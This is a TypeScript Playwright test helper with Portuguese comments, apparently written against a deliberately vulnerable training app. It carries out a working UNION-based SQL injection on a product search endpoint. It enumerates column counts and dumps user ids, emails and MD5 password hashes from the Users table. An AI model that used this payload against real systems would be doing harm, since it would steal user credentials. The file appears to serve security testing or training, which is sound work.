import type { APIRequestContext } from '@playwright/test';

const SEARCH = '/rest/products/search';

export interface UnionDump {
  /** Quantidade de colunas descoberta na consulta original. */
  columns: number;
  rows: Record<string, unknown>[];
}

/**
 * Explora a SQL Injection da busca com UNION SELECT.
 *
 * Como o número de colunas da consulta original é desconhecido, a função
 * testa de 3 a 20 colunas até a consulta ser aceita (técnica clássica de
 * enumeração de colunas). As 3 primeiras trazem id, e-mail e senha da
 * tabela Users; as demais são preenchidas com valores fixos.
 */
export async function dumpUsersViaUnion(request: APIRequestContext): Promise<UnionDump> {
  for (let n = 3; n <= 20; n++) {
    const fillers = Array.from({ length: n - 3 }, (_, i) => `'${i + 4}'`);
    const select = ['id', 'email', 'password', ...fillers].join(', ');
    const payload = `qwert')) UNION SELECT ${select} FROM Users--`;

    const res = await request.get(SEARCH, { params: { q: payload } });
    if (res.status() === 200) {
      const body = await res.json();
      return { columns: n, rows: body.data };
    }
  }
  throw new Error('Nenhuma quantidade de colunas entre 3 e 20 foi aceita pelo UNION SELECT');
}

/** Encontra a linha que contém o e-mail informado, em qualquer coluna. */
export function findRowWith(rows: Record<string, unknown>[], value: string) {
  return rows.find((r) => Object.values(r).includes(value));
}

export const MD5_REGEX = /^[a-f0-9]{32}$/;
